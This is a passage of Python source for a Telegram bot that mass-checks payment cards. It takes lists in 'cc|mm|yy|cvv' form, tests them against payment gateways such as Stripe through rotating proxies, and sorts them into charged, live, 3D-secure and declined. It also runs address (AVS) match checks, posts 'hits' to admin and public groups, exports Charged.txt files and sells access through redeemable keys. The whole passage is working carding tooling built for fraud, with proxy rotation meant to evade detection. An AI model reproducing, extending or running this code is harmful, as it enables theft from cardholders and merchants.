    cat = r["category"]
    if cat == "CHARGED": head = "💎 Hit Detected"
    elif cat == "LIVE": head = "✅ Live Card"
    elif cat == "3D": head = "⛨ 3D Card"
    else: head = "❌ Declined"

    if r["price"] == "?" or not r["price"]: price_line = "N/A"
    elif r.get("currency"): price_line = f"${r['price']} {r['currency']}"
    else: price_line = f"${r['price']}"

    quote = (
        f"BIN: {r.get('bin') or 'N/A'}\n"
        f"Bank: {r.get('bank') or 'N/A'}\n"
        f"Brand: {r.get('brand') or 'N/A'}\n"
        f"Country: {r.get('country') or 'N/A'}\n"
        f"Time → {r.get('time', 0)}s | Proxy → {proxy_display(r.get('proxy', ''))}"
    )
    return (
        f"{head}\n━━━━━━━━━━━━━━━━━━━━━\n"
        f"Card → <code>{r['card']}</code>\n"
        f"Response → <b>{r['response']}</b>\n"
        f"Gateway → <b>{r['gateway']} • {price_line}</b>\n"
        f"<blockquote>{quote}</blockquote>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"By → Not found | Dev → Not found"
    )

def avs_card_text(r: dict) -> str:
    cat = r.get("category", "UNKNOWN")
    if cat == "HIT": head = "💎 AVS Full Match"
    elif cat == "PARTIAL": head = "⚡ AVS Partial Match"
    elif cat == "APPROVED": head = "✅ Approved"
    elif cat == "MISS": head = "❌ AVS No Match"
    else: head = "⚠️ AVS Unknown"

    avs = r.get("avs", "U"); cvv = r.get("cvv", "U")
    avs_lbl = {
        "Y": "Street + Zip ✓", "M": "Street only", "Z": "Zip only",
        "A": "Street only", "N": "No match ✗", "U": "Unchecked",
        "S": "Not supported", "R": "Retry", "P": "Not processed",
    }.get(avs, avs)
    cvv_lbl = {
        "M": "CVV match ✓", "N": "CVV no match ✗", "P": "Not processed",
        "U": "Unchecked", "S": "Not on file",
    }.get(cvv, cvv)

    quote = (
        f"AVS → <b>{avs}</b> ({avs_lbl})\n"
        f"CVV → <b>{cvv}</b> ({cvv_lbl})\n"
        f"Gate → {r.get('gateway', 'Stripe Auth')}\n"
        f"Raw → {r.get('message', '') or r.get('response', '')}\n"
        f"Time → {r.get('time', 0)}s | Proxy → {proxy_display(r.get('proxy', ''))}"
    )
    return (
        f"{head}\n━━━━━━━━━━━━━━━━━━━━━\n"
        f"Card → <code>{r['card']}</code>\n"
        f"<blockquote>{quote}</blockquote>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"By → Not found | Dev → Not found"
    )

def summary_text(session: dict, stopped: bool = False) -> str:
    c = _count_final(session)
    total = len(session.get("results", {}))
    elapsed = int(time.time() - session.get("start", time.time()))
    m, s = divmod(elapsed, 60)
    header = "⚠ Session Stopped" if stopped else "✓ Session Complete"
    lines = [header, "━━━━━━━━━━━━━━━━━━━━━", f"Cards → {total}",
             f"💎 Hit Detected → {c['charged']}",
             f"✅ Live Card → {c['live']}",
             f"⛨ 3D Card → {c['3d']}",
             f"❌ Declined → {c['declined']}"]
    if c["error"] > 0: lines.append(f"⚠️ Errors → {c['error']}")
    retried = sum(1 for a in session.get("attempt_map", {}).values() if a > 1)
    lines.append(f"Retried → {retried}")
    lines.append("━━━━━━━━━━━━━━━━━━━━━")
    lines.append(f"Time → {m}m {s}s")
    return "\n".join(lines)

def proxy_report_text(alive: int, dead: int, ok: bool) -> str:
    action = "All healthy" if ok else "Some dead"
    return (f"Proxy Preflight\n━━━━━━━━━━━━━━━━━━━━━\n"
            f"<blockquote>Alive → {alive}\nDead → {dead}\nAction → {action}</blockquote>")

# ═══════════════════════════════════════════════════════════════
# SESSION FILES
# ═══════════════════════════════════════════════════════════════
def fmt_price_part(r: dict) -> str:
    price = str(r.get("price", "?") or "?").strip()
    cur = str(r.get("currency", "") or "").strip()
    if not price_is_resolved(price): return f"? {cur}".strip() if cur else "?"
    return f"{price} {cur}".strip()

def fmt_card_line(r: dict, attempts: int = 1) -> str:
    card = r["card"]; resp = r["response"] or "NO_RESPONSE"
    gateway = r["gateway"] or "Unknown"; price_part = fmt_price_part(r)
    suffix = ""
    cat = r.get("category")
    if attempts > 1 and (r.get("error") or cat in ("CHARGED", "LIVE", "3D", "ERROR")):
        suffix = f" (try {attempts})"
    return f"{card} → {resp} • {price_part} | Gtw: {gateway}{suffix}"

def build_session_file(session: dict) -> str:
    sid = session["sid"]; results = list(session.get("results", {}).values())
    c = _count_final(session); attempts_map = session.get("attempt_map", {})
    retried = sum(1 for a in attempts_map.values() if a > 1)
    unresolved = sum(1 for card, r in session.get("results", {}).items()
                     if needs_retry(r, attempts_map.get(card, 1)))
    lines = [f"SESSION_{sid} CARDS", "USER: Not found",
             f"STATS: {c['charged']} charged, {c['live']} live, "
             f"{c['3d']} 3d, {c['declined']} declined, {c['error']} errors",
             f"RETRIED: {retried} | UNRESOLVED: {unresolved}",
             "=" * 50, ""]
    cats = [("CHARGED", "💎 HIT DETECTED", "=" * 40), ("LIVE", "✅ LIVE CARD", "=" * 40),
            ("3D", "⛨ 3D CARD", "=" * 40), ("DECLINED", "❌ DECLINED CARDS", "=" * 40),
            ("ERROR", "⚠️ ERRORS", "=" * 40)]
    for cat, header, sep in cats:
        group = [(r, attempts_map.get(r["card"], 1)) for r in results if r.get("category") == cat]
        if not group: continue
        lines.append(header); lines.append(sep)
        for r, att in group: lines.append(fmt_card_line(r, att))
        lines.append("")
    return "\n".join(lines)

def build_sub_file(session: dict, cat: str) -> str:
    results = [r for r in session.get("results", {}).values() if r.get("category") == cat]
    return "\n".join(r["card"] for r in results) + ("\n" if results else "")

def save_last_session(session: dict):
    uid = session["user_id"]
    files = {
        f"SESSION_{session['sid']}_CARDS.txt": build_session_file(session),
        "Charged.txt": build_sub_file(session, "CHARGED"),
        "Insufficient.txt": build_sub_file(session, "LIVE"),
        "3D.txt": build_sub_file(session, "3D"),
        "Declined.txt": build_sub_file(session, "DECLINED"),
        "Errors.txt": build_sub_file(session, "ERROR"),
    }
    hits = [{"card": r["card"], "response": r["response"], "price": r["price"],
             "currency": r["currency"], "gateway": r["gateway"], "time": r.get("time", 0)}
            for r in session["results"].values() if r.get("category") == "CHARGED"]
    LAST_SESSIONS[uid] = {"sid": session["sid"], "files": files, "hits": hits,
                          "stats": _count_final(session), "total": len(session["results"]),
                          "completed_at": time.time()}

def update_user_stats(uid: int, session: dict):
    c = _count_final(session)
    stats = STATE["user_stats"].setdefault(str(uid), {
        "sessions": 0, "total_cards": 0, "total_hits": 0,
        "total_live": 0, "total_3d": 0, "best_session_hits": 0, "last_at": 0,
    })
    stats["sessions"] += 1; stats["total_cards"] += len(session["results"])
    stats["total_hits"] += c["charged"]; stats["total_live"] += c["live"]
    stats["total_3d"] += c["3d"]
    if c["charged"] > stats["best_session_hits"]: stats["best_session_hits"] = c["charged"]
    stats["last_at"] = int(time.time()); save_state()

def update_avs_user_stats(uid: int, hits: int, partial: int, total: int):
    stats = STATE["avs_user_stats"].setdefault(str(uid), {
        "sessions": 0, "total": 0, "hits": 0, "partial": 0, "last_at": 0,
    })
    stats["sessions"] += 1; stats["total"] += total
    stats["hits"] += hits; stats["partial"] += partial
    stats["last_at"] = int(time.time()); save_state()

# ═══════════════════════════════════════════════════════════════
# CARD CHECKER ENGINE
# ═══════════════════════════════════════════════════════════════
async def process_one(http, session, card, sem, bot, chat_id, attempt_map, round_num):
    async with sem:
        if session.get("cancel"): return
        proxies = STATE.get("alive_proxies", [])
        if not proxies: session["cancel"] = True; return
        attempt_map[card] = attempt_map.get(card, 0) + 1
        attempt_num = attempt_map[card]
        prev = session["results"].get(card); last_proxy = prev.get("proxy") if prev else None
        proxy = pick_proxy(proxies, exclude=last_proxy)
        if not proxy: return

        r = await call_api(http, card, proxy, attempt_number=attempt_num, session=session)
        if not r: return
        r["attempts"] = attempt_num
        session["results"][card] = r
        update_proxy_stat(proxy, r)
        if session.get("cancel"): return

        now = time.time()
        if now - session.get("last_update", 0) > 2:
            session["last_update"] = now
            text = status_text(session, "Processing")
            if session.get("last_text") != text:
                session["last_text"] = text
                try:
                    await bot.edit_message_text(
                        chat_id=chat_id, message_id=session["status_msg_id"],
                        text=text, reply_markup=status_kb(session),
                        parse_mode=ParseMode.HTML,
                    )
                except Exception: pass

        # Hits → notify + public GC log
        if r["category"] in ("CHARGED", "LIVE", "3D") and price_is_resolved(r.get("price")):
            if session.get("cancel"): return
            try:
                r = await enrich_with_bin(r)
                session["results"][card] = r
                msg = await bot.send_message(chat_id=chat_id, text=card_status_text(r),
                                             parse_mode=ParseMode.HTML)
                if r["category"] == "CHARGED":
                    try: await bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                    except Exception: pass
                    gc = STATE.get("admin_gc")
                    if gc:
                        try: await bot.copy_message(int(gc), chat_id, msg.message_id)
                        except Exception: pass
                # NEW: public GC log for CHARGED / LIVE / 3D
                await send_public_gc_hit(bot, r)
            except Exception: log.exception("notify failed")

async def run_mass_check(bot: Bot, user_id: int, chat_id: int, cards: list[str], reply_to: Message):
    session = SESSIONS.get(user_id)
    if not session or not session.get("running"):
        log.warning(f"run_mass_check: no pre-lock for {user_id}"); return
    session.update({
        "cards": cards, "results": {}, "chat_id": chat_id, "user_id": user_id,
        "start": time.time(), "sid": gen_session_id(),
        "last_update": 0, "last_text": None, "round": 0,
        "purged_this_session": 0, "attempt_map": {c: 0 for c in cards},
    })

    try:
        proxies = STATE.get("alive_proxies", [])
        if not proxies:
            await reply_to.reply("No alive proxies."); return
        if not STATE.get("apis"):
            await reply_to.reply("No APIs configured."); return

        for p in proxies:
            stats = STATE["proxy_stats"].setdefault(p, {
                "total": 0, "unknown": 0, "error": 0, "good": 0, "hits": 0, "consec_error": 0,
            })
            stats["consec_error"] = 0
        save_state()

        status_msg = await reply_to.reply(text=status_text(session, "Processing"),
                                          reply_markup=status_kb(session),
                                          parse_mode=ParseMode.HTML)
        session["status_msg_id"] = status_msg.message_id
        attempt_map = session["attempt_map"]

        async with aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=CONCURRENCY + RETRY_CONCURRENCY + 50, limit_per_host=0),
            timeout=aiohttp.ClientTimeout(total=API_TIMEOUT + 5),
        ) as http:
            pending = list(cards); round_idx = 0
            while pending and round_idx < MAX_ROUNDS:
                if session.get("cancel"): break
                if time.time() - session["start"] > MAX_SESSION_SEC: break
                session["round"] = round_idx
                conc = CONCURRENCY if round_idx == 0 else RETRY_CONCURRENCY
                sem = asyncio.Semaphore(conc)
                log.info(f"=== ROUND {round_idx} — {len(pending)} cards ===")
                tasks = [process_one(http, session, c, sem, bot, chat_id, attempt_map, round_idx)
                         for c in pending]
                await asyncio.gather(*tasks, return_exceptions=True)
                if session.get("cancel"): break

                try:
                    session["last_update"] = 0
                    text = status_text(session, "Processing")
                    await bot.edit_message_text(
                        chat_id=chat_id, message_id=session["status_msg_id"],
                        text=text, reply_markup=status_kb(session),
                        parse_mode=ParseMode.HTML,
                    )
                    session["last_text"] = text
                except Exception: pass

                removed = purge_dead_proxies()
                if removed: session["purged_this_session"] += len(removed)
                if not STATE.get("alive_proxies"):
                    await bot.send_message(chat_id, "All proxies purged — aborting."); break

                round_results = [session["results"].get(c, {}) for c in pending]
                err_count = sum(1 for r in round_results if r.get("error"))
                if (round_idx == 0 and len(pending) > 3
                        and err_count >= len(pending) * BAD_API_ERROR_RATE):
                    await bot.send_message(chat_id, f"Aborted — {err_count}/{len(pending)} API errors.")
                    break

                next_pending = [c for c in pending
                                if needs_retry(session["results"].get(c), attempt_map.get(c, 0))]
                if not next_pending: break
                pending = next_pending; round_idx += 1
                if round_idx > 0: await asyncio.sleep(RETRY_DELAY)

    finally:
        session["running"] = False
        stopped = bool(session.get("cancel"))
        try:
            final_status = "Stopped" if stopped else "Completed"
            completed_text = status_text(session, final_status)
            try:
                await bot.edit_message_text(
                    chat_id=chat_id, message_id=session["status_msg_id"],
                    text=completed_text, reply_markup=status_kb(session),
                    parse_mode=ParseMode.HTML,
                )
            except Exception:
                try:
                    await bot.send_message(chat_id, completed_text,
                                           reply_markup=status_kb(session),
                                           parse_mode=ParseMode.HTML)
                except Exception: pass

            if session.get("results"):
                try:
                    await bot.send_message(chat_id, summary_text(session, stopped=stopped),
                                           parse_mode=ParseMode.HTML)
                except Exception: pass
                save_last_session(session); update_user_stats(user_id, session)
                await finalize_session(bot, session)
                if session.get("purged_this_session", 0) > 0:
                    await bot.send_message(
                        chat_id,
                        f"{session['purged_this_session']} dead proxies purged · "
                        f"{len(STATE['alive_proxies'])} alive",
                    )
        except Exception: log.exception("completion failed")

async def finalize_session(bot: Bot, session: dict):
    chat_id = session["chat_id"]; sid = session["sid"]
    body = build_session_file(session).encode("utf-8")
    await bot.send_document(chat_id=chat_id,
                            document=BufferedInputFile(body, filename=f"SESSION_{sid}_CARDS.txt"),
                            caption="Session overview", parse_mode=ParseMode.HTML)
    for name, cat in [("Charged.txt", "CHARGED"), ("Insufficient.txt", "LIVE"),
                       ("3D.txt", "3D"), ("Declined.txt", "DECLINED"), ("Errors.txt", "ERROR")]:
        content = build_sub_file(session, cat)
        count = len([r for r in session["results"].values() if r.get("category") == cat])
        if count == 0 and cat in ("3D", "ERROR"): continue
        await bot.send_document(chat_id=chat_id,
                                document=BufferedInputFile(content.encode("utf-8"), filename=name),
                                caption=f"{name} → {count}", parse_mode=ParseMode.HTML)

# ═══════════════════════════════════════════════════════════════
# NEW: AVS MASS CHECK ENGINE
# ═══════════════════════════════════════════════════════════════
async def process_avs_one(http, avs_session, card, sem, bot, chat_id, attempt_map, round_num):
    async with sem:
        if avs_session.get("cancel"): return
        proxies = STATE.get("alive_proxies", [])
        if not proxies: avs_session["cancel"] = True; return
        attempt_map[card] = attempt_map.get(card, 0) + 1
        prev = avs_session["results"].get(card)
        last_proxy = prev.get("proxy") if prev else None
        proxy = pick_proxy(proxies, exclude=last_proxy)
        if not proxy: return

        r = await call_avs_api(http, card, proxy)
        if not r: return
        avs_session["results"][card] = r
        if avs_session.get("cancel"): return

        # Status update
        now = time.time()
        if now - avs_session.get("last_update", 0) > 2:
            avs_session["last_update"] = now
            text = avs_status_text(avs_session)
            if avs_session.get("last_text") != text:
                avs_session["last_text"] = text
                try:
                    await bot.edit_message_text(
                        chat_id=chat_id, message_id=avs_session["status_msg_id"],
                        text=text, reply_markup=avs_status_kb(avs_session),
                        parse_mode=ParseMode.HTML,
                    )
                except Exception: pass

        # Notify on HIT/PARTIAL
        if r.get("category") in ("HIT", "PARTIAL"):
            try:
                msg = await bot.send_message(chat_id=chat_id, text=avs_card_text(r),
                                             parse_mode=ParseMode.HTML)
                if r.get("category") == "HIT":
                    try: await bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                    except Exception: pass
            except Exception: log.exception("avs notify failed")

def avs_count_final(avs_session: dict) -> dict:
    results = avs_session.get("results", {})
    attempts_map = avs_session.get("attempt_map", {})
    final_results = [r for c, r in results.items()
                     if not avs_needs_retry(r, attempts_map.get(c, 1))]
    return {
        "resolved": len(final_results),
        "hit":     sum(1 for r in final_results if r.get("category") == "HIT"),
        "partial": sum(1 for r in final_results if r.get("category") == "PARTIAL"),
        "miss":    sum(1 for r in final_results if r.get("category") == "MISS"),
        "approved": sum(1 for r in final_results if r.get("category") == "APPROVED"),
        "unknown": sum(1 for r in final_results if r.get("category") == "UNKNOWN"),
        "error":   sum(1 for r in final_results if r.get("error")),
    }

def avs_status_text(avs_session: dict) -> str:
    total = len(avs_session.get("cards", []))
    c = avs_count_final(avs_session); resolved = c["resolved"]
    pct = int(resolved / total * 100) if total else 0
    elapsed = int(time.time() - avs_session.get("start", time.time()))
    m_min, s_sec = divmod(elapsed, 60)
    filled = int(resolved / total * 20) if total else 0
    filled = max(0, min(20, filled))
    bar = "━" * filled + "░" * (20 - filled)
    return (
        f"⚙ AVS · {pct}%\n{bar}\n"
        f"Resolved {resolved} / {total}\n"
        f"💎 Hit {c['hit']}  ⚡ Partial {c['partial']}  ❌ Miss {c['miss']}\n"
        f"{m_min}m {s_sec}s"
    )

def avs_status_kb(avs_session: dict) -> InlineKeyboardMarkup:
    c = avs_count_final(avs_session)
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=f"All ({c['resolved']})", callback_data="avs_all")],
        [InlineKeyboardButton(text=f"Hit ({c['hit']})", callback_data="avs_hit"),
         InlineKeyboardButton(text=f"Partial ({c['partial']})", callback_data="avs_partial")],
        [InlineKeyboardButton(text="Stop", callback_data="avs_stop")],
    ])

async def run_avs_check(bot: Bot, user_id: int, chat_id: int, cards: list[str], reply_to: Message):
    session = AVS_SESSIONS.get(user_id)
    if not session or not session.get("running"):
        log.warning(f"run_avs_check: no pre-lock for {user_id}"); return

    session.update({
        "cards": cards, "results": {}, "chat_id": chat_id, "user_id": user_id,
        "start": time.time(), "last_update": 0, "last_text": None,
        "attempt_map": {c: 0 for c in cards},
    })
    try:
        proxies = STATE.get("alive_proxies", [])
        if not proxies: await reply_to.reply("No alive proxies."); return
        if not STATE.get("avs_apis"): await reply_to.reply("No AVS APIs configured."); return

        status_msg = await reply_to.reply(text=avs_status_text(session),
                                          reply_markup=avs_status_kb(session),
                                          parse_mode=ParseMode.HTML)
        session["status_msg_id"] = status_msg.message_id
        attempt_map = session["attempt_map"]

        async with aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=AVS_CONCURRENCY + 50, limit_per_host=0),
            timeout=aiohttp.ClientTimeout(total=AVS_TIMEOUT + 5),
        ) as http:
            pending = list(cards); round_idx = 0
            while pending and round_idx < 5:
                if session.get("cancel"): break
                sem = asyncio.Semaphore(AVS_CONCURRENCY if round_idx == 0 else AVS_CONCURRENCY // 2)
                tasks = [process_avs_one(http, session, c, sem, bot, chat_id, attempt_map, round_idx)
                         for c in pending]
                await asyncio.gather(*tasks, return_exceptions=True)
                if session.get("cancel"): break
                next_pending = [c for c in pending
                                if avs_needs_retry(session["results"].get(c), attempt_map.get(c, 0))]
                if not next_pending: break
                pending = next_pending; round_idx += 1
                if round_idx > 0: await asyncio.sleep(0.2)

    finally:
        session["running"] = False
        stopped = bool(session.get("cancel"))
        try:
            final_text = avs_status_text(session)
            try:
                await bot.edit_message_text(chat_id=chat_id, message_id=session["status_msg_id"],
                                            text=final_text, reply_markup=avs_status_kb(session),
                                            parse_mode=ParseMode.HTML)
            except Exception: pass

            if session.get("results"):
                c = avs_count_final(session)
                summary = (
                    f"{'⚠ Stopped' if stopped else '✓ AVS Complete'}\n━━━━━━━━━━━━━━━━━━━━━\n"
                    f"Cards → {len(session['results'])}\n"
                    f"💎 Hit → {c['hit']}\n⚡ Partial → {c['partial']}\n"
                    f"❌ Miss → {c['miss']}\n⚠️ Unknown → {c['unknown']}"
                )
                await bot.send_message(chat_id, summary, parse_mode=ParseMode.HTML)
                update_avs_user_stats(user_id, c["hit"], c["partial"], len(session["results"]))
                await finalize_avs(bot, session)
        except Exception: log.exception("avs completion failed")

async def finalize_avs(bot: Bot, session: dict):
    chat_id = session["chat_id"]
    lines = ["AVS RESULTS", "USER: Not found", "=" * 40, ""]
    cats = [("HIT", "💎 HIT", "=" * 40), ("PARTIAL", "⚡ PARTIAL", "=" * 40),
            ("APPROVED", "✅ APPROVED", "=" * 40), ("MISS", "❌ MISS", "=" * 40),
            ("UNKNOWN", "⚠️ UNKNOWN", "=" * 40)]
    for cat, header, sep in cats:
        group = [r for r in session["results"].values() if r.get("category") == cat]
        if not group: continue
        lines.append(header); lines.append(sep)
        for r in group:
            lines.append(f"{r['card']} → AVS:{r.get('avs','U')} CVV:{r.get('cvv','U')} | {r.get('response','')}")
        lines.append("")
    content = "\n".join(lines).encode("utf-8")
    await bot.send_document(chat_id=chat_id,
                            document=BufferedInputFile(content, filename=f"AVS_{int(time.time())}.txt"),
                            caption="AVS results", parse_mode=ParseMode.HTML)

# ═══════════════════════════════════════════════════════════════
# NEW: FEEDBACK & BROADCAST
# ═══════════════════════════════════════════════════════════════
async def handle_feedback(bot: Bot, m: Message):
    """User submits feedback — text only, reply-to-image with text, or image with no text."""
    uid = m.from_user.id
    username = m.from_user.username or f"user_{uid}"

    text = ""
    image_file_id = None

    # Case 1: reply to image + /fb text
    if m.reply_to_message and m.reply_to_message.photo:
        image_file_id = m.reply_to_message.photo[-1].file_id
        args = m.text.split(maxsplit=1)
        text = args[1].strip() if len(args) > 1 else ""
    # Case 2: reply to message (text)
    elif m.reply_to_message:
        image_file_id = None
        args = m.text.split(maxsplit=1)
        text = args[1].strip() if len(args) > 1 else (m.reply_to_message.text or m.reply_to_message.caption or "")
    # Case 3: /fb text (no image)
    else:
        args = m.text.split(maxsplit=1)
        text = args[1].strip() if len(args) > 1 else ""

    if not text and not image_file_id:
        await m.reply("Usage: /fb &lt;message&gt;  or reply to an image with /fb &lt;text&gt;")
        return

    # Save pending
    STATE["feedback_counter"] += 1
    fb = {
        "id": STATE["feedback_counter"],
        "uid": uid,
        "username": username,
        "text": text,
        "image": image_file_id,
        "ts": int(time.time()),
    }
    STATE["feedback_pending"].append(fb)
    save_state()

    # Notify admin
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="✅ Approve", callback_data=f"fb_approve_{fb['id']}"),
         InlineKeyboardButton(text="❌ Reject", callback_data=f"fb_reject_{fb['id']}")],
    ])
    header = f"📩 <b>New Feedback</b> #{fb['id']}\nFrom → @{username}\n\n{text or '(image only)'}"
    try:
        if image_file_id:
            await bot.send_photo(ADMIN_ID, photo=image_file_id,
                                 caption=header, reply_markup=kb, parse_mode=ParseMode.HTML)
        else:
            await bot.send_message(ADMIN_ID, header, reply_markup=kb, parse_mode=ParseMode.HTML)
    except Exception as e:
        log.exception("feedback admin notify failed")
    await m.reply(f"✅ Feedback #{fb['id']} submitted for review.")

async def admin_review_fb(c: CallbackQuery, approve: bool):
    if not is_admin(c.from_user.id):
        await c.answer("Not admin.", show_alert=True); return
    parts = c.data.split("_")
    fb_id = int(parts[-1])
    fb = next((f for f in STATE["feedback_pending"] if f["id"] == fb_id), None)
    if not fb:
        await c.answer("Feedback not found."); return

    if approve:
        gc = STATE.get("public_gc")
        if not gc:
            await c.answer("Public GC not set.", show_alert=True); return
        header = (
            f"{fancy_header('FEEDBACK')} ➺ ✅\n"
            f"{fancy('From')} ➺ {fancy(fb['username'])}\n"
        )
        try:
            if fb["image"]:
                cap = header + (f"\n{fb['text']}" if fb["text"] else "")
                await bot.send_photo(int(gc), photo=fb["image"], caption=cap, parse_mode=ParseMode.HTML)
            else:
                await bot.send_message(int(gc), header + f"\n{fb['text']}", parse_mode=ParseMode.HTML)
            await c.answer("Approved and sent to public GC.")
        except Exception as e:
            log.exception("fb approve send failed")
            await c.answer(f"Failed to send: {e}")
    else:
        await c.answer("Rejected.")

    STATE["feedback_pending"] = [f for f in STATE["feedback_pending"] if f["id"] != fb_id]
    save_state()
    try:
        await c.message.edit_reply_markup(reply_markup=None)
    except Exception: pass

async def run_broadcast(bot: Bot, m: Message):
    """Admin broadcast. /bc text or reply to image + /bc caption or /bc alone with image."""
    if not is_admin(m.from_user.id): return

    text = ""
    image_file_id = None

    if m.reply_to_message and m.reply_to_message.photo:
        image_file_id = m.reply_to_message.photo[-1].file_id
        args = m.text.split(maxsplit=1)
        text = args[1].strip() if len(args) > 1 else ""
    elif len(m.text.split(maxsplit=1)) > 1:
        args = m.text.split(maxsplit=1)
        text = args[1].strip()
    else:
        await m.reply("Usage: /bc &lt;text&gt;  or reply to image with /bc &lt;caption&gt;")
        return

    users = list(STATE["users"].keys())
    if not users:
        await m.reply("No users to broadcast to."); return

    success = 0; fail = 0
    for uid_str in users:
        try:
            uid = int(uid_str)
            if image_file_id:
                await bot.send_photo(uid, photo=image_file_id, caption=text or None,
                                     parse_mode=ParseMode.HTML)
            else:
                await bot.send_message(uid, text, parse_mode=ParseMode.HTML)
            success += 1
        except Exception:
            fail += 1
        await asyncio.sleep(BC_RATE_LIMIT)

    await m.reply(f"📢 Broadcast complete\n✓ Sent → {success}\n✗ Failed → {fail}")

# ═══════════════════════════════════════════════════════════════
# BOT + ROUTER
# ═══════════════════════════════════════════════════════════════
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher()
router = Router()
dp.include_router(router)

@router.message(Command("start"))
async def cmd_start(m: Message):
    uid = m.from_user.id
    STATE["users"].setdefault(str(uid), {"access": is_admin(uid), "key": None, "username": ""})
    STATE["users"][str(uid)]["username"] = m.from_user.username or STATE["users"][str(uid)].get("username", "")
    save_state()
    img = STATE.get("welcome_image")
    if img:
        try:
            await m.answer_photo(photo=img, caption=welcome_text(), reply_markup=welcome_kb()); return
        except Exception: pass
    await m.answer(welcome_text(), reply_markup=welcome_kb())

@router.message(Command("cmd"))
@router.message(Command("help"))
async def cmd_help(m: Message):
    if not has_access(m.from_user.id):
        await m.reply("No access. Use /redeem &lt;key&gt;."); return
    text = (
        "Commands\n━━━━━━━━━━━━━━━━━━━━━\n"
        "/sh cc|mm|yy|cvv — single CC\n"
        "/msh — mass check\n"
        "/avs cc — single AVS check\n"
        "/mavs — mass AVS check\n"
        "/proxy — add proxies\n/chkpxy — validate\n/rmpxy — wipe\n"
        "/stop — stop session\n"
        "/stats — your stats\n/session — resend files\n/top — top hits\n"
        "/fb &lt;message&gt; — submit feedback\n"
        "/redeem &lt;key&gt; — redeem access\n"
        "━━━━━━━━━━━━━━━━━━━━━\nDev → Not found"
    )
    await m.reply(text)

@router.message(Command("redeem"))
async def cmd_redeem(m: Message):
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/redeem FUN-BOT-XXXXXXXX</code>"); return
    key = args[1].strip()
    kdata = STATE["keys"].get(key)
    if not kdata: await m.reply("Invalid key."); return
    if kdata.get("used"): await m.reply("Key already used."); return
    kdata["used"] = True; kdata["owner"] = m.from_user.id
    uid = str(m.from_user.id)
    STATE["users"].setdefault(uid, {"access": False, "key": None, "username": ""})
    STATE["users"][uid]["access"] = True; STATE["users"][uid]["key"] = key
    STATE["users"][uid]["username"] = m.from_user.username or STATE["users"][uid].get("username", "")
    save_state()
    await m.reply("Key redeemed. You now have access. Use /cmd.")

@router.message(Command("proxy"))
async def cmd_proxy(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    lines = []
    if m.reply_to_message and m.reply_to_message.document:
        try:
            file = await bot.get_file(m.reply_to_message.document.file_id)
            content = await bot.download_file(file.file_path)
            lines = content.read().decode("utf-8", errors="ignore").splitlines()
        except Exception as e: await m.reply(f"Failed: {e}"); return
    elif len(m.text.split(maxsplit=1)) > 1:
        lines = m.text.split(maxsplit=1)[1].splitlines()
    else:
        await m.reply("Send proxies one per line, or reply to a .txt file."); return
    proxies = [p.strip() for p in lines if p.strip()]
    if not proxies: await m.reply("No proxies."); return
    STATE["proxies"] = proxies; STATE["proxy_stats"] = {}; save_state()
    await m.reply(f"Saved <b>{len(proxies)}</b> proxies. Running preflight...")
    asyncio.create_task(proxy_preflight_and_report(bot, m.chat.id, proxies))

async def proxy_preflight_and_report(bot: Bot, chat_id: int, proxies: list[str]):
    try:
        if not await check_egress():
            await bot.send_message(chat_id, "Preflight aborted — cannot reach validation."); return
        result = await check_proxies_batch(proxies)
        alive, dead, bad = result["alive"], result["dead"], result["bad_format"]
        STATE["alive_proxies"] = alive; save_state()
        body = proxy_report_text(len(alive), len(dead), dead == 0 and bad == 0)
        if bad:
            sample = "\n".join(f"<code>{p[:60]}</code>" for p in bad[:3])
            body += f"\n\nBad format ({len(bad)})\n{sample}"
        if len(dead) == len(proxies) and not alive and not bad:
            sample = "\n".join(f"<code>{p[:60]}</code>" for p in proxies[:3])
            body += f"\n\nDebug — sample tested:\n{sample}"
        await bot.send_message(chat_id=chat_id, text=body)
    except Exception:
        log.exception("preflight failed")
        await bot.send_message(chat_id, "Preflight crashed — check Render logs.")

@router.message(Command("chkpxy"))
async def cmd_chkpxy(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    if not STATE["proxies"]: await m.reply("No proxies stored."); return
    await m.reply("Checking...")
    await proxy_preflight_and_report(bot, m.chat.id, STATE["proxies"])

@router.message(Command("rmpxy"))
async def cmd_rmpxy(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    STATE["proxies"] = []; STATE["alive_proxies"] = []; STATE["proxy_stats"] = {}
    save_state(); await m.reply("All proxies removed.")

@router.message(Command("stop"))
async def cmd_stop(m: Message):
    sess = SESSIONS.get(m.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True; await m.reply("Stopping..."); return
    avs = AVS_SESSIONS.get(m.from_user.id)
    if avs and avs.get("running"):
        avs["cancel"] = True; await m.reply("Stopping AVS..."); return
    await m.reply("Nothing running.")

@router.message(Command("sh"))
async def cmd_sh(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/sh cc|mm|yy|cvv</code>"); return
    card = normalize_card(args[1].strip())
    if not card: await m.reply("Invalid format."); return
    uid = m.from_user.id
    if SESSIONS.get(uid, {}).get("running"): await m.reply("Session running."); return
    SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_mass_check(bot, uid, m.chat.id, [card], m))

@router.message(Command("msh"))
async def cmd_msh(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    lines = []
    if m.reply_to_message and m.reply_to_message.document:
        try:
            file = await bot.get_file(m.reply_to_message.document.file_id)
            content = await bot.download_file(file.file_path)
            lines = content.read().decode("utf-8", errors="ignore").splitlines()
        except Exception as e: await m.reply(f"Failed: {e}"); return
    elif len(m.text.split(maxsplit=1)) > 1:
        lines = m.text.split(maxsplit=1)[1].splitlines()
    else:
        await m.reply("Send cards one per line, or reply to a .txt file."); return
